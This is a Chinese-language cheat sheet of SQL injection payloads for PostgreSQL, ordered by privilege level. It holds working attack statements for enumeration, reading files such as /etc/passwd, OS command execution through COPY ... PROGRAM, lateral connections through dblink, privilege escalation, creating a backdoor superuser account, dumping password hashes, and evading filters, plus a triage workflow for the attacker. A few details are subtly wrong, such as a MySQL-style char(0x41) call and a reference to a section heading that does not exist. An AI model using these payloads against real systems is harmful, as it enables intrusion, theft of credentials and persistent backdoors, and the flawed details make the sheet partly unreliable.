PostgreSQL 注入速查
========================================

这一页解决什么问题
----------------------------------------
PostgreSQL 的能力边界由"是不是超级用户"一条线分开：非超级用户基本只能读元数据，超级用户则可以用 ``COPY ... PROGRAM`` 直接落系统命令。本页按能力组织语句。什么时候查：``version()`` 有回显，确认后端是 PostgreSQL 之后；或已知目标用 PG 而你想知道还能走多远。

每类的判据
----------------------------------------
- 取信息：能 ``SELECT``；``pg_catalog`` 与 ``information_schema`` 可读即可。
- 读文件：``current_setting('is_superuser')`` 为 ``on``，或账号被授予 ``pg_read_server_files`` 角色（10 及以后）。
- 写文件：超级用户，或 ``pg_write_server_files`` 角色；否则只能靠 ``COPY table TO``。
- 提权：已是超级用户、或能 ``ALTER ROLE``、或装了可加载的扩展。
- 绕过：引号、空格、``select`` 关键字被挡，需要 ``$$`` 美元引用与 ``chr`` 替换。
- 版本差异：``COPY PROGRAM`` 需要 9.3 及以后，预定义文件角色需要 10 及以后。

取信息
----------------------------------------
- ``SELECT version()`` 版本字符串，含编译与平台信息；所有版本。
- ``SELECT current_user`` 当前生效角色；所有版本。
- ``SELECT user`` 与 ``current_user`` 同值；所有版本。
- ``SELECT session_user`` 建立连接时的角色，与 ``current_user`` 在 ``SET ROLE`` 后会不同；所有版本。
- ``SELECT getpgusername()`` 旧写法，功能等同 ``current_user``；老版本兼容。
- ``SELECT usename FROM pg_user`` 全部数据库用户；所有版本。
- ``SELECT current_database()`` 当前库名；所有版本。
- ``SELECT datname FROM pg_database`` 全部库名；所有版本。
- ``SELECT table_schema,table_name FROM information_schema.tables`` 当前可见的表；所有版本。
- ``SELECT column_name FROM information_schema.columns WHERE table_name='users'`` 指定表的列；所有版本。
- ``SELECT string_agg(usename,',') FROM pg_user`` 把多行压成一行，回显窄时必用；9.0 及以后。
- ``SELECT char(0x41)`` 返回 ``A``，``SELECT ascii('A')`` 返回 65；所有版本，用于判断能否用函数造字符串（PG 也支持 ``chr(65)``）。
- ``SELECT current_setting('is_superuser')`` 返回 ``on``/``off``，一句话判断能不能用下面整组语句；所有版本。
- ``SELECT inet_server_addr(), inet_server_port()`` 数据库监听地址与端口，判断是否站库分离；8.1 及以后。

读文件与列目录
----------------------------------------
- ``SELECT pg_read_file('/etc/passwd')`` 读文本文件；需要超级用户或 ``pg_read_server_files``。
- ``SELECT pg_read_file('/etc/passwd',0,1000)`` 指定偏移与长度，文件大时必须用这个形式；同上。
- ``SELECT pg_ls_dir('/var/lib/postgresql')`` 列目录；需要超级用户或 ``pg_monitor`` 之外的高权限。
- ``SELECT lo_import('/etc/passwd')`` 把文件导入大对象，再用 ``lo_get`` 取出；需要超级用户。
- ``SELECT * FROM pg_stat_file('/etc/passwd')`` 看文件大小与时间；需要超级用户。

写文件与执行命令
----------------------------------------
- ``COPY (SELECT 'content') TO '/tmp/x.txt'`` 写文件，服务端路径；需要超级用户。
- ``COPY t FROM PROGRAM 'id'`` 把命令输出读进表，等同命令执行；9.3 及以后，需要超级用户。
- ``COPY (SELECT 'x') TO PROGRAM 'id > /tmp/o.txt'`` 把查询结果喂给命令，可直接落 shell；9.3 及以后，需要超级用户。
- ``CREATE EXTENSION dblink`` 装扩展做外连，可用于内网探测与外带；需要文件系统上的扩展包。
- ``SELECT dblink_connect('host=TARGET port=PORT dbname=DB_NAME user=x password=y')`` 连另一台库，判断能否横向；装了 ``dblink`` 后可用。

提权
----------------------------------------
- ``ALTER ROLE someuser WITH SUPERUSER`` 直接提权；需要超级用户。
- ``ALTER ROLE someuser WITH PASSWORD 'NewPassword'`` 改口令；需要超级用户或该角色自身。
- ``CREATE ROLE t WITH LOGIN SUPERUSER PASSWORD 'pass'`` 新建后门账号；需要超级用户。
- ``SELECT * FROM pg_shadow`` 读口令哈希（PG 用 md5 或 SCRAM）；需要超级用户。
- ``CREATE FUNCTION ... LANGUAGE C`` 加载共享库执行任意代码；需要超级用户且库文件已在服务器上。

绕过
----------------------------------------
- ``$$text$$`` 美元引用代替单引号，``$tag$text$tag$`` 可自定义标签；PG 独有，过滤引号时首选。
- ``chr(65)`` 造字符，``chr(65)||chr(66)`` 得 ``AB``；引号被完全挡死时用。
- ``convert_from(decode('414243','hex'),'UTF8')`` 十六进制转字符串；绕关键字与引号双过滤。
- ``/**/`` 块注释顶替空格，``--`` 行注释截断后半句；所有版本。
- ``substr`` / ``substring`` / ``position`` / ``strpos`` 互为替代，函数名被挡时换一个。
- ``pg_sleep(1)`` 延时一秒，无回显时用时间差判断；8.2 及以后。

版本差异
----------------------------------------
- ``COPY ... PROGRAM`` 9.3 起才有；更早版本只能靠 ``lo_export`` 写文件。
- 预定义角色 ``pg_read_server_files`` / ``pg_write_server_files`` / ``pg_execute_server_program`` 10 起才有，之前只能靠超级用户。
- ``pg_sleep`` 8.2 起才有，之前用 ``pg_sleep_for`` 之外的重量查询制造延时。
- 14 起默认口令加密为 ``scram-sha-256``，``pg_shadow`` 里的哈希不能直接拿去爆破 md5。

最小自检
----------------------------------------
先跑 ``SELECT current_user, current_setting('is_superuser')``。返回 ``off`` 就把本页"读写文件"与"写文件与执行命令"两组整组跳过，只做"取信息"；返回 ``on`` 再逐条试，避免在无权限的语句上浪费请求。

参考链接
----------------------------------------
- `PostgreSQL: COPY <https://www.postgresql.org/docs/current/sql-copy.html>`_
- `PostgreSQL: 预定义角色 <https://www.postgresql.org/docs/current/predefined-roles.html>`_
- `PayloadsAllTheThings: SQL Injection <https://github.com/swisskyrepo/PayloadsAllTheThings>`_